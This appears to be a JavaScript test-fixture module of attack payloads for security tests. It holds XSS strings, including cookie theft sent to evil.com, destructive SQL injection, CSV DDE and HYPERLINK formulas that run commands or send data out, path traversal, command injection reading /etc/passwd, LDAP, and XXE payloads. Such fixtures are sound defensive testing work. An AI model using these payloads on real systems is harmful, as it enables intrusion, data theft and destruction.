/**
 * Security Test Fixtures
 * 
 * Comprehensive test data for security-related tests including
 * XSS prevention, SQL injection, input validation, and rate limiting.
 * 
 * @module tests/fixtures/security
 */

// ============================================================================
// XSS ATTACK VECTORS
// ============================================================================

/**
 * Basic XSS attack vectors
 */
export const basicXssVectors = [
  '<script>alert("xss")</script>',
  '<script>alert(1)</script>',
  '<script>document.location="http://evil.com/steal?cookie="+document.cookie</script>',
  '<script src="http://evil.com/malicious.js"></script>',
];

/**
 * Event handler XSS vectors
 */
export const eventHandlerXssVectors = [
  '<img src=x onerror=alert(1)>',
  '<img src="x" onerror="alert(1)">',
  '<svg onload=alert(1)>',
  '<body onload=alert(1)>',
  '<input onfocus=alert(1) autofocus>',
  '<div onmouseover=alert(1)>hover me</div>',
  '<marquee onstart=alert(1)>',
  '<video><source onerror=alert(1)>',
];

/**
 * Encoded XSS vectors
 */
export const encodedXssVectors = [
  '%3Cscript%3Ealert(1)%3C/script%3E',
  '&#60;script&#62;alert(1)&#60;/script&#62;',
  '\\x3Cscript\\x3Ealert(1)\\x3C/script\\x3E',
  '\\u003Cscript\\u003Ealert(1)\\u003C/script\\u003E',
  'data:text/html,<script>alert(1)</script>',
  'javascript:alert(1)',
  'vbscript:msgbox(1)',
];

/**
 * Attribute breaking XSS vectors
 */
export const attributeBreakingXssVectors = [
  '"><script>alert(1)</script>',
  "' onclick='alert(1)'",
  '" onmouseover="alert(1)"',
  '"><img src=x onerror=alert(1)>',
  "' onfocus='alert(1)' autofocus='",
];

/**
 * HTML tag injection vectors
 */
export const htmlInjectionVectors = [
  '<iframe src="http://evil.com">',
  '<object data="http://evil.com">',
  '<embed src="http://evil.com">',
  '<link rel="stylesheet" href="http://evil.com/malicious.css">',
  '<base href="http://evil.com">',
];

/**
 * Advanced/obscure XSS vectors
 */
export const advancedXssVectors = [
  '<svg/onload=alert(1)>',
  '<math><maction actiontype=statusline#http://evil.com xlink:href=javascript:alert(1)>CLICKME',
  '<a href="javas cript:alert(1)">click</a>',
  '<img src=# onload=alert(1)>',
  '"><svg/onload=\'alert`1`\'>',
  '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
  '<svg><set onbegin=alert(1) attributeName=x dur=1s>',
];

/**
 * All XSS vectors combined
 */
export const allXssVectors = [
  ...basicXssVectors,
  ...eventHandlerXssVectors,
  ...encodedXssVectors,
  ...attributeBreakingXssVectors,
  ...htmlInjectionVectors,
  ...advancedXssVectors,
];

// ============================================================================
// SQL INJECTION VECTORS
// ============================================================================

/**
 * Basic SQL injection vectors
 */
export const basicSqlVectors = [
  "' OR '1'='1",
  "' OR '1'='1'--",
  "' OR '1'='1'/*",
  "' OR '1'='1' #",
  "admin'--",
  "1' OR '1'='1",
];

/**
 * UNION-based SQL injection vectors
 */
export const unionSqlVectors = [
  "' UNION SELECT NULL--",
  "' UNION SELECT NULL, NULL--",
  "' UNION SELECT * FROM users--",
  "' UNION SELECT username, password FROM users--",
  "' UNION ALL SELECT NULL, NULL, NULL--",
];

/**
 * Blind SQL injection vectors
 */
export const blindSqlVectors = [
  "' AND 1=1--",
  "' AND 1=2--",
  "' AND SLEEP(5)--",
  "' AND BENCHMARK(10000000, SHA1('test'))--",
  "'; WAITFOR DELAY '0:0:5'--",
];

/**
 * Stacked queries SQL injection vectors
 */
export const stackedSqlVectors = [
  "'; DROP TABLE users;--",
  "'; DELETE FROM users;--",
  "'; INSERT INTO users VALUES ('hacker', 'password');--",
  "'; UPDATE users SET password='hacked';--",
  "'; TRUNCATE TABLE users;--",
];

/**
 * Error-based SQL injection vectors
 */
export const errorBasedSqlVectors = [
  "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version())))--",
  "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT user()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
];

/**
 * All SQL injection vectors combined
 */
export const allSqlVectors = [
  ...basicSqlVectors,
  ...unionSqlVectors,
  ...blindSqlVectors,
  ...stackedSqlVectors,
  ...errorBasedSqlVectors,
];

// ============================================================================
// CSV INJECTION VECTORS
// ============================================================================

/**
 * CSV formula injection vectors
 */
export const csvFormulaVectors = [
  '=SUM(A1:A10)',
  '+SUM(A1:A10)',
  '-SUM(A1:A10)',
  '@SUM(A1:A10)',
  '=1+1',
  '+1+1',
  '-1+1',
  '@1+1',
];

/**
 * CSV DDE (Dynamic Data Exchange) injection vectors
 */
export const csvDdeVectors = [
  "=cmd|'/C calc'!A0",
  '=cmd|\'\\n/C calc\'!A0',
  '=MSEXCEL|\'\\..\\..\\..\\Windows\\System32\\cmd.exe /c calc\'!\'\'',
  '+cmd|\'\\n/C notepad\'!A0',
  '-cmd|\'\\n/C shutdown /r /t 0\'!A0',
];

/**
 * CSV HYPERLINK injection vectors
 */
export const csvHyperlinkVectors = [
  '=HYPERLINK("http://evil.com/steal?data="&A1,"Click")',
  '=HYPERLINK("http://evil.com?cookie="&ENCODEURL(GetObject("script:http://evil.com/steal.sct")),"Click")',
];

/**
 * All CSV injection vectors combined
 */
export const allCsvInjectionVectors = [
  ...csvFormulaVectors,
  ...csvDdeVectors,
  ...csvHyperlinkVectors,
];

// ============================================================================
// SENSITIVE DATA PATTERNS FOR REDACTION TESTING
// ============================================================================

/**
 * Sensitive data samples
 */
export const sensitiveDataSamples = {
  password: 'MySecretPassword123!',
  api_key: 'sk-abc123def456ghi789',
  apiKey: 'api_key_1234567890abcdef',
  token: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ',
  secret: 'super_secret_value_12345',
  authorization: 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9',
  cookie: 'session=abc123; auth=xyz789',
  credit_card: '4111111111111111',
  creditCard: '4111-1111-1111-1111',
  ssn: '123-45-6789',
  email: 'private.user@company.com',
};

/**
 * Nested object with sensitive data
 */
export const nestedSensitiveData = {
  user: {
    name: 'John Doe',
    credentials: {
      password: 'secret123',
      apiKey: 'key-12345',
    },
  },
  config: {
    database: {
      connection_string: 'mysql://user:password@localhost:3306/db',
    },
    auth: {
      jwt_secret: 'my-jwt-secret',
    },
  },
};

// ============================================================================
// INPUT VALIDATION TEST DATA
// ============================================================================

/**
 * Valid email samples
 */
export const validEmails = [
  'user@example.com',
  'user.name@example.com',
  'user+tag@example.com',
  'user@subdomain.example.com',
  'user@example.co.uk',
];

/**
 * Invalid email samples
 */
export const invalidEmails = [
  'invalid',
  'invalid@',
  '@example.com',
  'user@',
  'user@.com',
  'user@example',
  'user name@example.com',
  '',
  'user@example..com',
];

/**
 * Valid order ID samples
 */
export const validOrderIds = [
  'ORD-12345',
  'ORD-00001',
  'ORD-99999',
  'ORD-12345678',
];

/**
 * Invalid order ID samples
 */
export const invalidOrderIds = [
  'ORDER-123',
  'ORD123',
  'ORD-',
  'ORD-ABC',
  'ord-12345',
  '',
  'ORD-12345; DROP TABLE orders;--',
];

/**
 * Valid tracking number samples
 */
export const validTrackingNumbers = [
  'TRK123456789',
  '1Z999AA10123456784',
  'JD014600001912345678',
];

/**
 * Invalid tracking number samples
 */
export const invalidTrackingNumbers = [
  'TRK',
  '',
  '<script>alert(1)</script>',
  'TRK123456789012345678901234567890',
];

// ============================================================================
// UNICODE AND ENCODING ATTACKS
// ============================================================================

/**
 * Unicode attack vectors
 */
export const unicodeAttackVectors = [
  '\u0000', // Null byte
  '\uFEFF', // BOM
  '\u202E', // RTL override
  '\u200B', // Zero-width space
  '\uD800', // Invalid surrogate
  '\uFFFF', // Non-character
  'test\u0000hidden',
  '\u202EgnirtS desreveR',
];

/**
 * Encoding bypass attempts
 */
export const encodingBypassVectors = [
  'test%00hidden',
  'test\x00hidden',
  '%2e%2e%2f', // ../
  '%252e%252e%252f', // Double encoded ../
  '..%c0%af', // Overlong UTF-8
  '..%c1%9c', // Overlong UTF-8
];

// ============================================================================
// RATE LIMITING TEST FIXTURES
// ============================================================================

/**
 * Rate limit configuration samples
 */
export const rateLimitConfigs = {
  strict: {
    windowMs: 60000, // 1 minute
    maxRequests: 10,
    message: 'Too many requests, please try again later',
  },
  moderate: {
    windowMs: 60000,
    maxRequests: 100,
    message: 'Rate limit exceeded',
  },
  lenient: {
    windowMs: 60000,
    maxRequests: 1000,
    message: 'Please slow down',
  },
};

/**
 * Client identifiers for rate limit testing
 */
export const clientIdentifiers = [
  '192.168.1.1',
  '10.0.0.1',
  'user-abc123',
  'api-client-xyz',
  'anonymous',
];

// ============================================================================
// PATH TRAVERSAL VECTORS
// ============================================================================

/**
 * Path traversal attack vectors
 */
export const pathTraversalVectors = [
  '../../../etc/passwd',
  '..\\..\\..\\windows\\system32\\config\\sam',
  '....//....//....//etc/passwd',
  '..%2f..%2f..%2fetc%2fpasswd',
  '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
];

// ============================================================================
// COMMAND INJECTION VECTORS
// ============================================================================

/**
 * Command injection attack vectors
 */
export const commandInjectionVectors = [
  '; cat /etc/passwd',
  '| cat /etc/passwd',
  '& cat /etc/passwd',
  '`cat /etc/passwd`',
  '$(cat /etc/passwd)',
  '&& whoami',
  '|| whoami',
  '\n cat /etc/passwd',
];

// ============================================================================
// LDAP INJECTION VECTORS
// ============================================================================

/**
 * LDAP injection attack vectors
 */
export const ldapInjectionVectors = [
  '*)(uid=*))(|(uid=*',
  '*)(&',
  '*)(objectclass=*)',
  '*()|%26\'',
];

// ============================================================================
// XML/XXE INJECTION VECTORS
// ============================================================================

/**
 * XML/XXE injection attack vectors
 */
export const xmlInjectionVectors = [
  '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
  '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/data">]>',
  '<![CDATA[<script>alert(1)</script>]]>',
];

// ============================================================================
// EXPORTS
// ============================================================================

export default {
  xss: allXssVectors,
  sql: allSqlVectors,
  csv: allCsvInjectionVectors,
  sensitive: sensitiveDataSamples,
  emails: { valid: validEmails, invalid: invalidEmails },
  orderIds: { valid: validOrderIds, invalid: invalidOrderIds },
  tracking: { valid: validTrackingNumbers, invalid: invalidTrackingNumbers },
  unicode: unicodeAttackVectors,
  encoding: encodingBypassVectors,
  rateLimit: rateLimitConfigs,
  pathTraversal: pathTraversalVectors,
  commandInjection: commandInjectionVectors,
  ldap: ldapInjectionVectors,
  xml: xmlInjectionVectors,
};
